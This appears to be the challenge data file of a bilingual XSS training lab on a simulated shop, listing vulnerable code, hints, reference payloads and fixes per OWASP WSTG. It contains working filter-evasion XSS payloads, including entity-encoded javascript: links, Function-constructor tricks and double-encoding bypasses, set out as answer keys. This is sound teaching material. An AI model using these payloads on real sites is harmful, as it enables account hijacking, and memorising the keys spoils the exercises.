      L("Los formatos «seguros» como Markdown también generan HTML. Si el enlace [texto](url) no valida el esquema después de decodificar, las entidades HTML lo esconden del filtro.", "«Safe» formats like Markdown also generate HTML. If the [text](url) link does not validate the scheme after decoding, HTML entities hide it from the filter."),
      L("En el informe: dónde está, cómo se reproduce (petición exacta), prueba inofensiva, impacto razonado (sesión, acciones como la víctima, phishing) y la corrección por contexto. Sin tocar datos reales.", "In the report: where it is, how to reproduce it (exact request), harmless proof, reasoned impact (session, actions as the victim, phishing) and the context-specific fix. Without touching real data."),
    ],
    res: ["psstored", "psxss", "owprev", "wstg"],
    ch: [
      { id: "s09-ticket", kind: "stored", ctx: "html", lvl: 3, wstg: "INPV-02",
        t: L("XSS ciego en el panel de soporte", "Blind XSS in the support panel"),
        brief: L("Abres un ticket. Tú solo ves «Ticket recibido»; el asunto se muestra en el panel del agente, que lo revisa y pulsa sus enlaces. El marco muestra ese panel.", "You open a ticket. You only see «Ticket received»; the subject is shown in the agent's panel, who reviews it and clicks its links. The frame shows that panel."),
        field: { label: L("Asunto del ticket", "Ticket subject"), ph: "No me llega el pedido", where: "form", name: "asunto" },
        code: {
          u: "do { $prev = $a; $a = preg_replace('#</?script[^>]*>#i', '', $a); } while ($a !== $prev);  // repite hasta limpiar",
          r: "do {\n  $prev = $a;\n  $a = preg_replace('#</?script[^>]*>#i', '', $a);\n  $a = preg_replace('/on\\w+\\s*=/i', 'x=', $a);   // cualquier evento\n} while ($a !== $prev);",
        },
        build: (P, k) => {
          let a = P, prev;
          do { prev = a; a = F.stripScriptCI(a); if (k === "r") a = a.replace(/on\w+\s*=/gi, "x="); } while (a !== prev);
          return page({ site: "Aurora · soporte (agente)", path: "/agente/tickets/7731", body: `<h1>Ticket 7731</h1><div class="box"><table><tr><th>Asunto</th><td>${a}</td></tr><tr><th>Cliente</th><td>cliente@aurora.lab</td></tr></table><p><a href="/agente/tickets">Volver a la cola</a></p></div>` });
        },
        hints: [
          L("No ves la respuesta, pero el agente sí. Empieza por un payload que funcione en el cuerpo HTML.", "You do not see the response, but the agent does. Start with a payload that works in the HTML body."),
          L("Usuario: el bucle quita <script> de forma fiable, pero no otras etiquetas con eventos.", "User: the loop removes <script> reliably, but not other tags with events."),
          L("Root: ya no hay eventos. Pero el agente pulsa los enlaces del ticket.", "Root: no more events. But the agent clicks the ticket's links."),
        ],
        ref: { u: "<img src=x onerror=alert(1)>", r: "<a href=\"javascript:alert(1)\">Ver adjunto</a>" },
        why: L("Aunque el filtro no deja eventos ni scripts, el HTML que queda tiene otros caminos a JavaScript (javascript: en enlaces, formularios, SVG…). Y como lo ve un usuario con privilegios, el impacto es mayor.", "Even though the filter leaves no events or scripts, the remaining HTML has other paths to JavaScript (javascript: in links, forms, SVG…). And since a privileged user sees it, the impact is higher."),
        fix: L("Codifica el asunto en el panel (los paneles internos también son salida). Añade una CSP estricta al panel de administración y revisa qué ven los agentes.", "Encode the subject in the panel (internal panels are output too). Add a strict CSP to the admin panel and review what agents see."),
      },
      { id: "s09-markdown", kind: "stored", ctx: "url", lvl: 3, wstg: "INPV-02",
        t: L("Enlaces en Markdown", "Markdown links"),
        brief: L("Las notas del pedido admiten Markdown: [texto](url) se convierte en un enlace. El resto del texto se codifica bien.", "Order notes accept Markdown: [text](url) becomes a link. The rest of the text is encoded properly."),
        field: { label: L("Nota en Markdown", "Markdown note"), ph: "Mira [la guía](https://aurora.lab/guia)", where: "form", name: "nota" },
        code: {
          u: "texto = escapeHtml(texto);\nhtml = texto.replace(/\\[(.*?)\\]\\((\\S*?)\\)/g, (m, t, url) =>\n  '<a href=\"' + url.replace(/\"/g, '&quot;') + '\">' + t + '</a>');",
          r: "html = texto.replace(/\\[(.*?)\\]\\((\\S*?)\\)/g, (m, t, url) => {\n  if (/^\\s*javascript:/i.test(url)) url = '#';      // filtro de esquema\n  return '<a href=\"' + url.replace(/\"/g, '&quot;') + '\">' + t + '</a>';\n});\n// el href se decodifica DESPUÉS, al analizar el HTML",
        },
        build: (P, k) => {
          const html = F.mdLinks(P, k === "r");
          return page({ site: "Aurora · pedidos", path: "/pedidos/4821/notas", body: `<h1>Notas del pedido</h1><div class="box"><p>${html}</p></div>` });
        },
        hints: [
          L("Escribe un enlace normal en Markdown y mira el HTML que genera.", "Write a normal Markdown link and look at the HTML it generates."),
          L("Usuario: la URL del enlace no se valida; la víctima lo pulsa.", "User: the link URL is not validated; the victim clicks it."),
          L("Root: el filtro mira el texto antes de que el navegador decodifique las entidades del atributo. ¿Cómo se escriben los dos puntos como entidad HTML?", "Root: the filter checks the text before the browser decodes the attribute's entities. How do you write a colon as an HTML entity?"),
        ],
        ref: { u: "[clic](javascript:alert(1))", r: "[clic](javascript&colon;alert(1))" },
        why: L("El filtro compara la cadena en bruto, pero el navegador decodifica &colon; (y &#58;, &#x3a;…) al leer el atributo. Validar antes de decodificar es validar otra cosa.", "The filter compares the raw string, but the browser decodes &colon; (and &#58;, &#x3a;…) when reading the attribute. Validating before decoding validates something else."),
        fix: L("Usa una biblioteca de Markdown con saneado (por ejemplo marked + DOMPurify), valida la URL ya parseada con una lista blanca de esquemas y codifica el href completo, incluido &.", "Use a Markdown library with sanitising (for example marked + DOMPurify), validate the parsed URL against a scheme allowlist and encode the whole href, & included."),
      },
    ]},
  /* ---------------- S10 ---------------- */
  { id: "s10", icon: "key-round", mins: 40, wstg: ["INPV-01", "CLNT-03"],
    title: L("Codificaciones y evasión avanzada", "Encodings and advanced evasion"),
    goal: L("Esquivar filtros de palabras con escapes, entidades y llamadas indirectas, y ver qué pasa cuando se decodifica después de validar.", "Dodge word filters with escapes, entities and indirect calls, and see what happens when data is decoded after validation."),
    theory: [
      L("Un filtro y un navegador casi nunca ven el mismo texto. El navegador decodifica entidades HTML en los atributos, interpreta escapes \\u0061 en JavaScript, quita tabuladores de las URL y puede decodificar de nuevo si el servidor lo hace. Cada diferencia es un hueco.", "A filter and a browser almost never see the same text. The browser decodes HTML entities in attributes, interprets \\u0061 escapes in JavaScript, strips tabs from URLs and may decode again if the server does. Every difference is a gap."),
      L("Para llamar a una función sin nombrarla: window['al'+'ert'], el constructor de Function ([].constructor.constructor('…')()), escapes Unicode en el identificador o base64 con atob. Todas llegan al mismo sitio por caminos que un filtro de palabras no ve.", "To call a function without naming it: window['al'+'ert'], the Function constructor ([].constructor.constructor('…')()), Unicode escapes in the identifier or base64 with atob. All reach the same place through paths a word filter does not see."),
      L("Decodificar después de validar es un error clásico: el filtro comprueba el texto codificado (%3C no es <) y luego el servidor lo decodifica y ya es HTML. El orden correcto es decodificar, validar y, por último, codificar para el contexto de salida.", "Decoding after validating is a classic mistake: the filter checks the encoded text (%3C is not <) and then the server decodes it and it is HTML. The right order is decode, validate and, last, encode for the output context."),
      L("La chuleta de payloads del laboratorio agrupa estas técnicas («Codificaciones y entidades», «Sin paréntesis, sin palabras, sin comillas»). Úsala como inspiración y escribe el payload mínimo para cada filtro.", "The lab's payload cheat sheet groups these techniques («Encodings and entities», «No parentheses, no words, no quotes»). Use it as inspiration and write the minimal payload for each filter."),
    ],
    res: ["pbox", "owprev", "psctx"],
    ch: [
      { id: "s10-palabras", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("Sin la palabra alert", "Without the word alert"),
        brief: L("El filtro sustituye alert, confirm, prompt, print y solved. En root vetan también los nombres que dan acceso a window.", "The filter replaces alert, confirm, prompt, print and solved. At root they also ban the names that give access to window."),
        field: { label: L("Parámetro mensaje de /contacto", "mensaje parameter of /contact"), ph: "Hola equipo", where: "param", name: "mensaje" },
        code: {
          u: "$m = preg_replace('/alert|confirm|prompt|print|solved/i', '[bloqueado]', $_GET['mensaje']);",
          r: "$m = preg_replace('/alert|confirm|prompt|print|solved|eval|window|self|top|globalThis|frames|parent|document|Function/i', '[bloqueado]', $_GET['mensaje']);",
        },
        build: (P, k) => page({ path: "/contacto?mensaje=" + enc(P), body: `<h1>Contacto</h1><div class="box"><p>Tu mensaje: ${P.replace(k === "r" ? /alert|confirm|prompt|print|solved|eval|window|self|top|globalThis|frames|parent|document|Function/gi : /alert|confirm|prompt|print|solved/gi, "[bloqueado]")}</p></div>` }),
        hints: [
          L("El filtro busca palabras en el texto. JavaScript permite construir un nombre a partir de trozos.", "The filter looks for words in the text. JavaScript lets you build a name from pieces."),
          L("Usuario: window['al'+'ert'] llama a alert sin escribir la palabra completa.", "User: window['al'+'ert'] calls alert without writing the whole word."),
          L("Root: window también está vetado. Todas las funciones heredan el constructor de Function: [].constructor.constructor('…')() compila texto como código.", "Root: window is banned too. Every function inherits the Function constructor: [].constructor.constructor('…')() compiles text as code."),
        ],
        ref: { u: "<img src=x onerror=window['al'+'ert'](1)>", r: "<img src=x onerror=[].constructor.constructor('al'+'ert(1)')()>" },
        why: L("Las listas de palabras no entienden JavaScript: concatenación, acceso por corchetes y constructores llegan a la misma función sin nombrarla. Cuanto más crece la lista, más rutas quedan.", "Word lists do not understand JavaScript: concatenation, bracket access and constructors reach the same function without naming it. The longer the list grows, the more routes remain."),
        fix: L("No filtres palabras: codifica la salida para que no haya etiqueta que ejecute nada, y añade una CSP sin 'unsafe-eval' para que Function y eval no compilen texto.", "Do not filter words: encode the output so no tag runs anything, and add a CSP without 'unsafe-eval' so Function and eval cannot compile text."),
      },
      { id: "s10-unicode", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("Entidades y escapes", "Entities and escapes"),
        brief: L("El filtro de palabras mira el texto en bruto. En root también vetan las entidades numéricas (&#).", "The word filter looks at the raw text. At root numeric entities (&#) are banned too."),
        field: { label: L("Parámetro bio de /autor", "bio parameter of /author"), ph: "Escribo sobre seguridad", where: "param", name: "bio" },
        code: {
          u: "$b = preg_replace('/alert|confirm|prompt|print|solved/i', '[bloqueado]', $_GET['bio']);",
          r: "$b = preg_replace('/alert|confirm|prompt|print|solved|&#/i', '[bloqueado]', $_GET['bio']);",
        },
        build: (P, k) => page({ path: "/autor?bio=" + enc(P), body: `<h1>Autor</h1><div class="box"><p>${P.replace(k === "r" ? /alert|confirm|prompt|print|solved|&#/gi : /alert|confirm|prompt|print|solved/gi, "[bloqueado]")}</p></div>` }),
        hints: [
          L("Necesitas un evento que llame a la función, pero sin que el texto contenga la palabra completa.", "You need an event that calls the function, but without the text containing the whole word."),
          L("Usuario: dentro de un atributo, el navegador decodifica entidades HTML antes de ejecutar el JavaScript: &#97; es la letra a.", "User: inside an attribute, the browser decodes HTML entities before running the JavaScript: &#97; is the letter a."),
          L("Root: &# está vetado. En JavaScript, un identificador admite escapes Unicode: \\u0061 es la letra a.", "Root: &# is banned. In JavaScript an identifier accepts Unicode escapes: \\u0061 is the letter a."),
        ],
        ref: { u: "<img src=x onerror=&#97;lert(1)>", r: "<img src=x onerror=\\u0061lert(1)>" },
        why: L("El navegador aplica dos decodificaciones que el filtro no ve: entidades HTML en el atributo y escapes Unicode en el identificador. Un filtro de texto nunca ve el nombre real.", "The browser applies two decodings the filter does not see: HTML entities in the attribute and Unicode escapes in the identifier. A text filter never sees the real name."),
        fix: L("Codifica la salida (&lt; en lugar de <). Si tienes que aceptar HTML, un saneador basado en un analizador real, que trabaja con el DOM ya decodificado.", "Encode the output (&lt; instead of <). If you must accept HTML, a sanitiser built on a real parser, which works on the already-decoded DOM."),
      },
      { id: "s10-doble", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("Decodificar después de validar", "Decoding after validating"),
        brief: L("El servidor codifica < y >, y después decodifica el texto «por si venía con %XX». En root también borra %3C y %3E.", "The server encodes < and > and then decodes the text «in case it came with %XX». At root it also deletes %3C and %3E."),
        field: { label: L("Parámetro titulo de /enlace", "titulo parameter of /link"), ph: "Mi artículo", where: "param", name: "titulo" },
        code: {
          u: "$t = htmlspecialchars($_GET['titulo']);\n$t = urldecode($t);            // ¿decodifica DESPUÉS?\n?><h2><?= $t ?></h2>",
          r: "$t = htmlspecialchars($_GET['titulo']);\n$t = preg_replace('/%3[CE]/i', '', $t);   // una pasada\n$t = urldecode($t);\n?><h2><?= $t ?></h2>",
        },
        build: (P, k) => { let t = k === "r" ? F.html(P).replace(/%3[CE]/gi, "") : F.angles(P); try { t = decodeURIComponent(t); } catch (e) {} return page({ path: "/enlace?titulo=" + enc(P), body: `<h1>Enlace</h1><div class="box"><h2>${t}</h2></div>` }); },
        hints: [
          L("Escribe %3Cb%3Ehola%3C/b%3E y mira si sale en negrita: el texto codificado esquiva la validación.", "Type %3Cb%3Ehola%3C/b%3E and see if it shows in bold: the encoded text dodges the validation."),
          L("Usuario: codifica con %XX los caracteres que el filtro busca (< es %3C, > es %3E, el espacio %20).", "User: encode with %XX the characters the filter looks for (< is %3C, > is %3E, space is %20)."),
          L("Root: borran %3C y %3E una sola vez. Escribe uno dentro de otro para que, al borrar el de dentro, se forme el de fuera.", "Root: they delete %3C and %3E only once. Write one inside another so that deleting the inner one forms the outer one."),
        ],
        ref: { u: "%3Csvg%20onload%3Dalert(1)%3E", r: "%3%3cCsvg%20onload%3Dalert(1)%3%3eE" },
        why: L("El orden importa: decodificar después de validar deja pasar justo lo que el filtro quería parar. Y un borrado de una pasada se puede reconstruir, igual que en los filtros de <script>.", "Order matters: decoding after validating lets through exactly what the filter wanted to stop. And a single-pass deletion can be rebuilt, just like in <script> filters."),
        fix: L("Decodifica primero (una sola vez), valida el resultado y codifica por último con htmlspecialchars para el contexto de salida. Nunca decodifiques la salida ya codificada.", "Decode first (exactly once), validate the result and encode last with htmlspecialchars for the output context. Never decode output that is already encoded."),
      },
    ]},
];

/* Auditoría: mini-auditorías de caja negra al estilo WSTG. Varios parámetros, uno vulnerable por variante:
   hay que probarlos todos con un canario, identificar el contexto y documentar. */
const AUDITS = [
  { id: "a01", icon: "crosshair", mins: 25, wstg: ["INPV-01"],
    title: L("WSTG-INPV-01 · catálogo con tres parámetros", "WSTG-INPV-01 · catalogue with three parameters"),
    goal: L("Encontrar qué parámetro del catálogo refleja sin codificar y en qué contexto.", "Find which catalogue parameter reflects unencoded and in which context."),
    brief: L("Alcance: GET /catalogo de la Tienda Aurora (simulada). Parámetros: q, orden y vista. Sin código fuente: caja negra.", "Scope: GET /catalogo of the (simulated) Aurora Shop. Parameters: q, orden and vista. No source code: black box."),
    steps: [
      L("Identifica los puntos de entrada: los tres parámetros de la URL.", "Identify the entry points: the three URL parameters."),
      L("Manda un canario distinto en cada uno (q=xq1&orden=xo2&vista=xv3) y localízalo en la pestaña «Respuesta HTML».", "Send a different canary in each (q=xq1&orden=xo2&vista=xv3) and locate it in the «HTML response» tab."),
      L("Para cada reflejo, anota el contexto (cuerpo, atributo, script) y qué caracteres sobreviven.", "For each reflection, note the context (body, attribute, script) and which characters survive."),
      L("Prueba el payload mínimo para ese contexto y documenta la petición exacta.", "Try the minimal payload for that context and document the exact request."),
    ],
    ch: [
      { id: "a01-catalogo", kind: "reflected", ctx: "audit", lvl: 2, wstg: "INPV-01",
        t: L("Catálogo: q, orden y vista", "Catalogue: q, orden and vista"),
        brief: L("Escribe la query string completa. Usuario y root tienen un parámetro vulnerable distinto.", "Write the full query string. User and root each have a different vulnerable parameter."),
        field: { label: L("Query string de /catalogo", "/catalogo query string"), ph: "q=zapatillas&orden=precio&vista=lista", where: "qs", name: "qs" },
        code: {
          u: "GET /catalogo?q=zapatillas&orden=precio&vista=lista\n(caja negra: lanza y mira la pestaña «Respuesta HTML»)",
          r: "GET /catalogo?q=zapatillas&orden=precio&vista=lista\n(root: el equipo arregló un parámetro… y no el otro)",
        },
        build: (P, k) => {
          const p = new URLSearchParams(P), q = p.get("q") || "", o = p.get("orden") || "precio", v = p.get("vista") || "lista";
          const oJs = k === "r" ? JSON.stringify(o).replace(/</g, "\\u003c") : `'${o}'`;
          const vAttr = k === "r" ? `<div class='lista ${F.noDq(v)}'>` : `<div class="lista ${F.html(v)}">`;
          return page({ path: "/catalogo?" + P, body: `<h1>Catálogo</h1><div class="box"><h2>Resultados para: ${F.html(q)}</h2>${vAttr}<p>Zapatilla Nimbo · 89 €</p><p>Zapatilla Brisa · 74 €</p></div><p class="muted small">Orden: <span id="ord"></span></p></div><script>var orden = ${oJs}; document.getElementById('ord').textContent = orden;<\/script>` });
        },
        hints: [
          L("Un canario por parámetro y busca cada uno en la pestaña «Respuesta HTML».", "One canary per parameter, then find each one in the «HTML response» tab."),
          L("Usuario: uno de ellos cae dentro de una cadena JavaScript con comillas simples, sin escapar.", "User: one of them lands inside an unescaped single-quoted JavaScript string."),
          L("Root: el JavaScript ya usa JSON. Mira el atributo class: ¿qué comillas usa ahora y qué se codifica?", "Root: the JavaScript now uses JSON. Look at the class attribute: which quotes does it use now and what is encoded?"),
        ],
        ref: { u: "q=zapatillas&orden=';alert(1)//", r: "q=zapatillas&vista=' onmouseover=alert(1) x='" },
        why: L("Cada parámetro tiene su contexto y su propia codificación (o la falta de ella). Por eso WSTG-INPV-01 pide probarlos todos: arreglar uno no dice nada de los demás.", "Each parameter has its own context and encoding (or lack of it). That is why WSTG-INPV-01 asks you to test them all: fixing one says nothing about the others."),
        fix: L("Codificación por contexto en los tres: entidades HTML con comillas en q y vista (ENT_QUOTES), JSON con < escapado en orden. Valida además vista y orden contra listas cerradas (lista|cuadricula, precio|nombre).", "Context encoding in all three: HTML entities with quotes for q and vista (ENT_QUOTES), JSON with < escaped for orden. Also validate vista and orden against closed lists (lista|cuadricula, precio|nombre)."),
      },
    ]},
  { id: "a02", icon: "database", mins: 25, wstg: ["INPV-02"],
    title: L("WSTG-INPV-02 · perfil público", "WSTG-INPV-02 · public profile"),
    goal: L("Encontrar qué campo del perfil se guarda y se sirve sin protección.", "Find which profile field is stored and served unprotected."),
    brief: L("Alcance: POST /perfil (campos nombre, bio y web) y su vista pública /u/tu-alias, que ven otros clientes.", "Scope: POST /perfil (fields nombre, bio and web) and its public view /u/your-alias, which other customers see."),
    steps: [
      L("Localiza dónde se guarda cada campo y dónde vuelve a mostrarse (aquí: la vista pública).", "Find where each field is stored and where it is shown again (here: the public view)."),
      L("Guarda canarios distintos y revisa cómo sale cada uno.", "Save different canaries and check how each one comes out."),
      L("Ten en cuenta contextos de URL: un campo «web» suele acabar en un href.", "Consider URL contexts: a «web» field usually ends up in an href."),
      L("Documenta quién vería el payload (otros clientes, moderadores) para razonar el impacto.", "Document who would see the payload (other customers, moderators) to reason about impact."),
    ],
    ch: [
      { id: "a02-perfil", kind: "stored", ctx: "audit", lvl: 2, wstg: "INPV-02",
        t: L("Perfil: nombre, bio y web", "Profile: nombre, bio and web"),
        brief: L("Escribe los campos como nombre=…&bio=…&web=…. El marco muestra la vista pública que ven los demás.", "Write the fields as nombre=…&bio=…&web=…. The frame shows the public view others see."),
        field: { label: L("Campos del formulario (formato query string)", "Form fields (query string format)"), ph: "nombre=Ana&bio=Corredora&web=https://ana.dev", where: "qs", name: "perfil" },
        code: {
          u: "POST /perfil  nombre=…&bio=…&web=…\nGET  /u/ana   (vista pública)",
          r: "POST /perfil  nombre=…&bio=…&web=…\n(root: la bio ya se codifica)",
        },
        build: (P, k) => {
          const p = new URLSearchParams(P), n = p.get("nombre") || "Ana", b = p.get("bio") || "", w = p.get("web") || "";
          const bio = k === "r" ? F.html(b) : b;
          const web = k === "r" ? F.html(w) : (/^https?:\/\//i.test(w) ? F.html(w) : "#");
          return page({ path: "/u/ana", body: `<h1>${F.html(n)}</h1><div class="box"><p>${bio}</p><p><a href="${web}">Mi web</a></p></div>` });
        },
        hints: [
          L("Tres campos, tres salidas distintas. Pon un canario en cada uno.", "Three fields, three different outputs. Put a canary in each."),
          L("Usuario: la bio se pinta como HTML.", "User: the bio is printed as HTML."),
          L("Root: la web solo se codifica; ya no se comprueba que empiece por http.", "Root: the website is only encoded; nobody checks it starts with http any more."),
        ],
        ref: { u: "nombre=Ana&bio=<img src=x onerror=alert(1)>", r: "nombre=Ana&web=javascript:alert(1)" },
        why: L("Un XSS almacenado en un perfil público lo ejecuta cada visitante. Al arreglar la bio olvidaron que la web es un contexto de URL, donde la codificación HTML no basta.", "Stored XSS in a public profile runs for every visitor. While fixing the bio they forgot that the website is a URL context, where HTML encoding is not enough."),
        fix: L("Codifica todos los campos al mostrarlos y valida la web con new URL() y lista blanca de esquemas (https:, http:) al guardarla y al mostrarla.", "Encode every field on output and validate the website with new URL() and a scheme allowlist (https:, http:) both when saving and when showing it."),
      },
    ]},
  { id: "a03", icon: "waypoints", mins: 25, wstg: ["CLNT-01"],
    title: L("WSTG-CLNT-01 · panel con pestañas", "WSTG-CLNT-01 · tabbed panel"),
    goal: L("Seguir dos fuentes del fragmento hasta sus sumideros.", "Follow two fragment sources to their sinks."),
    brief: L("Alcance: /panel. El JavaScript lee tab y aviso del fragmento (#tab=…&aviso=…). Revisa el JavaScript en la pestaña «Respuesta HTML» y encuentra el sumidero explotable.", "Scope: /panel. The JavaScript reads tab and aviso from the fragment (#tab=…&aviso=…). Review the JavaScript in the «HTML response» tab and find the exploitable sink."),
    steps: [
      L("Busca las fuentes en el JavaScript: location.hash, location.search, document.referrer, postMessage.", "Find the sources in the JavaScript: location.hash, location.search, document.referrer, postMessage."),
      L("Sigue cada fuente hasta su uso: ¿innerHTML, eval, setTimeout con cadena, href?", "Follow each source to its use: innerHTML, eval, setTimeout with a string, href?"),
      L("Prueba solo el sumidero peligroso con el payload mínimo para su contexto.", "Test only the dangerous sink with the minimal payload for its context."),
      L("Recuerda que el fragmento no llega al servidor: los registros del servidor no lo verán.", "Remember the fragment never reaches the server: server logs will not see it."),
    ],
    ch: [
      { id: "a03-panel", kind: "dom", ctx: "audit", lvl: 2, wstg: "CLNT-01",
        t: L("Panel: tab y aviso", "Panel: tab and aviso"),
        brief: L("Escribe el fragmento sin #, por ejemplo tab=resumen&aviso=Hola.", "Write the fragment without #, for example tab=resumen&aviso=Hola."),
        field: { label: L("Fragmento de /panel (sin #)", "/panel fragment (without #)"), ph: "tab=resumen&aviso=Bienvenido", where: "hash", name: "hash" },
        code: {
          u: "var p = new URLSearchParams(location.hash.slice(1));\n(caja negra: lee el JavaScript en «Respuesta HTML»)",
          r: "var p = new URLSearchParams(location.hash.slice(1));\n(root: arreglaron un sumidero… ¿y el otro?)",
        },
        build: (P, k) => {
          const sinks = k === "r"
            ? "document.getElementById('aviso').textContent = aviso; setTimeout(\"mostrar('\" + tab + \"')\", 0);"
            : "document.getElementById('aviso').innerHTML = aviso; mostrar(tab);";
          return page({ site: "Aurora · panel", path: "/panel", hash: P, body: `<h1>Panel</h1><div class="box"><p>Pestaña: <b id="tab"></b></p><p id="aviso" class="muted"></p></div><script>function mostrar(t){ document.getElementById('tab').textContent = t; } var p = new URLSearchParams(location.hash.slice(1)); var tab = p.get('tab') || 'resumen', aviso = p.get('aviso') || ''; ${sinks}<\/script>` });
        },
        hints: [
          L("Dos fuentes (tab, aviso). Lanza un canario en cada una y lee el script en «Respuesta HTML».", "Two sources (tab, aviso). Fire a canary in each and read the script in the «HTML response» tab."),
          L("Usuario: aviso acaba en innerHTML.", "User: aviso ends up in innerHTML."),
          L("Root: aviso ya usa textContent, pero tab entra en un setTimeout con cadena, entre comillas simples.", "Root: aviso now uses textContent, but tab goes into a setTimeout string, between single quotes."),
        ],
        ref: { u: "tab=resumen&aviso=<img src=x onerror=alert(1)>", r: "tab=');alert(1)//" },
        why: L("setTimeout con una cadena es eval con otro nombre. Arreglar el sumidero evidente (innerHTML) y dejar el de código es un error común.", "setTimeout with a string is eval under another name. Fixing the obvious sink (innerHTML) and leaving the code one is a common mistake."),
        fix: L("setTimeout(() => mostrar(tab), 0) y textContent. Valida tab contra una lista de pestañas existentes. Una CSP sin 'unsafe-eval' habría bloqueado el segundo sumidero.", "setTimeout(() => mostrar(tab), 0) and textContent. Validate tab against the list of existing tabs. A CSP without 'unsafe-eval' would have blocked the second sink."),
      },
    ]},
];
